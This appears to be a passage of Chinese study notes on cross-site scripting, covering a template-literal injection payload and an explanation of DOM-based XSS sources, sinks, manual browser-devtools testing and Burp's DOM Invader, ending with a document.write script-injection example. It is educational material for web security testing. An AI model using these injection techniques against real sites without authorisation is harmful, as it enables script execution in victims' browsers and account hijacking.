因为他被反引号包裹了，所以可以使用 js 的模板嵌入 `alert(1)`。

所以 payload 就是：

```
${alert(1)}
```

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_30_3.png)

## DOM 型 XSS

## 什么是 DOM 型 XSS

DOM 型 XSS 漏洞通常出现在：JavaScript 从可被攻击的来源（如 URL）取数据，再把它传入会动态执行代码的汇（sink），例如 `eval()` 或 `innerHTML`。攻击者因此能执行恶意 JavaScript，通常还可劫持其他用户的账户。

要实施这类攻击，你需要把数据放进源，让它经过传播到达汇，从而执行任意 JavaScript。

- **最常见的源是 URL**，通常通过 `window.location` 对象访问。
- 攻击者可以构造链接，把受害者引到存在漏洞的页面，其查询字符串和片段部分带着有效载荷。
- 某些情况下（例如 404 页面或运行 PHP 的网站），有效载荷也可以放在路径里。

## 如何测试 DOM 型跨站脚本

大多数 DOM XSS 漏洞可以用 Burp Suite 的网络漏洞扫描器快速、可靠地发现。手动测试通常需要用带开发者工具的浏览器（如 Chrome）：你需要逐一分析每一个可用的源，并逐个测试。

### 测试 HTML 汇

1. 先把一个随机的字母数字字符串放进源里（例如 `location.search`）。
2. 用开发者工具检查 HTML，找出这个字符串出现在哪里。
   - 浏览器的「查看源代码」不能用于 DOM XSS 测试，因为它看不到 JavaScript 对 HTML 所做的修改。
   - 在 Chrome 开发者工具里，用 `Control+F`（macOS 上是 `Command+F`）在 DOM 中搜索这个字符串。
3. 对 DOM 里字符串出现的每个位置识别其上下文，再据此细化输入，看它如何处理。
   - 例如字符串出现在双引号属性里，就试着注入双引号，看能否跳出该属性。

> 注意：不同浏览器处理 URL 编码的行为不同。Chrome、Firefox 和 Safari 会对 `location.search` 和 `location.hash` 做 URL 编码，IE11 和 Microsoft Edge（Chromium 之前的版本）不会。如果数据在进入处理前就被 URL 编码了，XSS 很可能无法成功。

### 测试 JavaScript 执行汇

测试这类汇稍难：输入不一定出现在 DOM 的任何地方，所以搜不到，需要用 JavaScript 调试器判断输入是否以及如何被送进汇。

1. 对每个潜在的源（例如 `location`），在页面 JavaScript 代码中找引用它的地方。用 `Control+Shift+F`（macOS 上是 `Command+Alt+F`）搜索全部 JavaScript。
2. 在源被读取的位置加断点，跟踪源的值如何被使用。可能会发现它被赋给其他变量；再用搜索跟踪这些变量，看它们是否被传入汇。
3. 发现某个汇被赋上来自源的数据时，用调试器把鼠标悬停在变量上查看其值，这样在数据进入汇之前就能看到。
4. 之后与 HTML 汇一样，细化输入，看能否成功实施攻击。

### 使用 DOM Invader 测试

在实际环境中识别并利用 DOM XSS 可能很繁琐，因为通常要手动翻查复杂、被压缩过的 JavaScript；不过如果用 Burp 的浏览器，可以使用其内置的 DOM Invader 扩展，它会帮你完成大量繁琐的工作。

## 利用不同源和汇的 DOM XSS

原则上，只要数据能从源沿某条路径传播到汇并被当作代码执行，网站就存在 DOM XSS。

实践中，不同源和汇有不同的属性和行为，这都会影响可利用性，也决定使用哪些技术；此外网站脚本可能对数据做验证或其他处理，尝试利用时也要跟着适应。相关汇有多种，详见下方列表。

`document.write` 这个汇会和 `script` 元素配合使用，因此可以用如下简单的有效载荷：

```js
document.write('... <script>alert(document.domain)</script> ...');

